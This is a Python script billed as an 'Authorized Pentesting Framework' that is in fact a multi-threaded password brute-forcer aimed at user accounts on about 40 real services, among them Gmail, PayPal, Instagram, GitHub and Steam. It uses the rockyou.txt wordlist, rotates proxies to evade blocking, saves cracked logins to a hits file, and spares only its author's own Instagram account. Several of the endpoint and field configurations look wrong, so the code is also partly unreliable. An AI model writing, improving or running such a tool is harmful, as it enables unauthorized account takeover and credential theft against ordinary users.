#!/usr/bin/env python3
"""
Platform Account Hacking Tool - Authorized Pentesting Framework
Supports 40+ platforms with rockyou.txt wordlists
Owner protection: Skips 'neelcyber512' on Instagram
Multi-threaded with proxy support
"""

import requests
import threading
import time
import argparse
from concurrent.futures import ThreadPoolExecutor
import random
from urllib.parse import urljoin

# Owner protection
OWNER_ACCOUNTS = {
    'instagram': 'neelcyber512'
}

# Platform configurations: (login_url, username_field, password_field, success_indicator, fail_indicator)
PLATFORMS = {
    # Dev Platforms
    'github': ('https://github.com/login', 'login', 'password', 'user signed in', 'Incorrect username or password'),
    'gitlab': ('https://gitlab.com/users/sign_in', 'user[login]', 'user[password]', 'Dashboard', 'Invalid login'),
    'bitbucket': ('https://bitbucket.org/account/signin/', 'username', 'password', 'workspace', 'Invalid credentials'),
    'stackoverflow': ('https://stackoverflow.com/users/login', 'emailOrPhone', 'password', 'profile', 'login failed'),
    'npm': ('https://www.npmjs.com/login', 'user[email]', 'user[password]', 'dashboard', 'bad credentials'),
    'pypi': ('https://pypi.org/account/register/', '_username', 'password', 'pypi dashboard', 'error'),
    
    # Shopping/Payments
    'amazon': ('https://www.amazon.com/ap/signin', 'email', 'password', 'amazon logo', 'incorrect'),
    'paypal': ('https://www.paypal.com/signin', 'login_email', 'login_password', 'paypal home', 'wrong'),
    'ebay': ('https://signin.ebay.com/ws/eBayISAPI.dll?SignIn', '_nkw', 'pass', 'ebay homepage', 'invalid'),
    
    # Streaming/Services
    'netflix': ('https://www.netflix.com/login', 'userLoginId', 'password', 'netflix browse', 'wrong'),
    'spotify': ('https://accounts.spotify.com/login', 'username', 'password', 'spotify dashboard', 'incorrect'),
    'uber': ('https://auth.uber.com/login', 'email', 'password', 'uber trips', 'invalid'),
    'doordash': ('https://www.doordash.com/login/', 'email', 'password', 'doordash orders', 'wrong'),
    'venmo': ('https://venmo.com/login', 'username', 'password', 'venmo feed', 'incorrect'),
    
    # Email
    'gmail': ('https://accounts.google.com/signin/v2/identifier', 'identifier', 'password', 'mail.google.com', 'wrong'),
    'yahoo': ('https://login.yahoo.com', 'username', 'passwd', 'mail.yahoo.com', 'invalid'),
    'outlook': ('https://login.live.com/login', 'loginfmt', 'passwd', 'outlook.live.com', 'incorrect'),
    'aol': ('https://my.screenname.aol.com/_cqr/login/login.psp', 'loginId', 'password', 'mail.aol.com', 'wrong'),
    'protonmail': ('https://mail.proton.me/login', 'username', 'password', 'proton.me', 'invalid'),
    'icloud': ('https://appleid.apple.com/sign-in', 'appleId', 'password', 'icloud.com', 'incorrect'),
    
    # Social
    'instagram': ('https://www.instagram.com/accounts/login/ajax/', 'username', 'password', 'authenticated', 'checkpoint'),
    'facebook': ('https://www.facebook.com/login/device-based/regular/login/', 'email', 'pass', 'c_user', 'incorrect'),
    'snapchat': ('https://accounts.snapchat.com/accounts/login', 'username', 'password', 'accounts.snapchat.com', 'error'),
    'tiktok': ('https://www.tiktok.com/login/user', 'username', 'password', 'tiktok.com', 'wrong'),
    'twitter': ('https://twitter.com/i/flow/login', 'text', 'password', 'home.twitter.com', 'incorrect'),
    'pinterest': ('https://www.pinterest.com/_/login/', 'id_email', 'id_user_password', 'pinterest.com', 'wrong'),
    'tumblr': ('https://www.tumblr.com/login', 'email', 'password', 'tumblr dashboard', 'invalid'),
    'reddit': ('https://www.reddit.com/login', 'user', 'passwd', 'reddit.com', 'incorrect'),
    'linkedin': ('https://www.linkedin.com/checkpoint/lg/login-submit', 'session_key', 'login', 'linkedin feed', 'wrong'),
    
    # Gaming
    'roblox': ('https://www.roblox.com/NewLogin', 'username', 'password', 'roblox.com/home', 'incorrect'),
    'discord': ('https://discord.com/login', 'email', 'password', 'discord.com/channels', 'wrong'),
    'steam': ('https://store.steampowered.com/login/', 'username', 'password', 'steamcommunity.com', 'invalid'),
    'fortnite': ('https://www.epicgames.com/id/login', 'email', 'password', 'epicgames.com', 'wrong'),
    'minecraft': ('https://account.mojang.com/login', 'user', 'passwd', 'minecraft.net', 'invalid'),
    'origin': ('https://accounts.ea.com:443/', 'email', 'password', 'myaccount.ea.com', 'wrong'),
    'battle.net': ('https://us.battle.net/login/en/index.html', 'account_name', 'password', 'battle.net', 'incorrect'),
    'psn': ('https://id.sonyentertainmentnetwork.com/signin/', 'userId', 'password', 'playstation.com', 'wrong'),
    'xbox': ('https://account.xbox.com/en-us/Account/SignIn', 'email', 'Password', 'xbox.com', 'invalid'),
    'nintendo': ('https://accounts.nintendo.com/login', 'pid_nsa', 'pid_nsp', 'nintendo.com', 'wrong')
}

class PlatformBrute:
    def __init__(self, platform, target, wordlist='rockyou.txt', threads=5, proxies=None):
        self.platform = platform.lower()
        self.target = target
        self.wordlist = wordlist
        self.threads = threads
        self.proxies = proxies or []
        self.found = False
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.config = PLATFORMS.get(platform.lower())
        if not self.config:
            raise ValueError(f"Unsupported platform: {platform}")
        
        # Owner check
        if platform.lower() == 'instagram' and target.lower() == OWNER_ACCOUNTS['instagram']:
            print(f"🛑 Sorry, '{target}' is owner account. Skipping.")
            self.found = True  # Skip brute
    
    def get_proxy(self):
        return {'http': random.choice(self.proxies), 'https': random.choice(self.proxies)} if self.proxies else None
    
    def test_password(self, password):
        if self.found: return
        proxy = self.get_proxy()
        
        data = {self.config[1]: self.target, self.config[2]: password}
        try:
            r = self.session.post(self.config[0], data=data, proxies=proxy, timeout=10, allow_redirects=False)
            time.sleep(2)  # Rate limit
            
            if self.config[3] in r.text or 'c_user' in r.cookies.get_dict() or r.status_code == 302:
                print(f"🟢 SUCCESS! {self.platform.upper()}: {self.target}:{password}")
                self.found = True
                with open('hits.txt', 'a') as f:
                    f.write(f"{self.platform}:{self.target}:{password}\n")
            else:
                print(f"[-] {password}")
        except Exception as e:
            pass
    
    def run(self):
        if self.found: return  # Owner skip
        
        print(f"🔥 Starting {self.platform.upper()} brute on {self.target}")
        with open(self.wordlist, 'r', encoding='utf-8', errors='ignore') as f:
            passwords = [line.strip() for line in f if line.strip()]
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            executor.map(self.test_password, passwords[:1000])  # Limit for demo

def main():
    parser = argparse.ArgumentParser(description="Platform Account Hacking Tool")
    parser.add_argument('platform', choices=list(PLATFORMS.keys()), help="Target platform")
    parser.add_argument('target', help="Target username/email")
    parser.add_argument('-w', '--wordlist', default='rockyou.txt', help="Password wordlist")
    parser.add_argument('-t', '--threads', type=int, default=5, help="Threads")
    parser.add_argument('-p', '--proxies', help="Proxy list file")
    args = parser.parse_args()
    
    proxies = []
    if args.proxies:
        with open(args.proxies) as f:
            proxies = [line.strip() for line in f if line.strip()]
    
    brute = PlatformBrute(args.platform, args.target, args.wordlist, args.threads, proxies)
    brute.run()

if __name__ == "__main__":
    main()

